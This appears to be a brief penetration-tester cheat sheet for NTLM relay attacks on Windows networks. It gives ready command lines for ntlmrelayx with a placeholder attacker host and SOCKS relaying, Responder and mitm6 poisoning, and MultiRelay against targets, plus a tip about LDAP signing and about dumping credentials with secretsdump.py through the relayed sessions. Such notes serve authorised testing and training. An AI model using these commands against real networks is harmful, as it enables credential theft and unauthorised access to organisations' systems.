**Ntlmrelayx**  
python ntlmrelayx.py -6 -wh attacker.testsegment.local -tf targets.txt -socks -smb2support  

-relaying ldap will not be possible if ldap signing is enabled , which is the most environments.  
-reliable tools to use with sockets created with ntlmrelayx are smbclient.py and secretsdump.py.  


python responder -I eth0 -rv  
python mitm6.py -d testsegment.local  
python multirelay -t <target> -u ALL ( or you can specify a username here )  



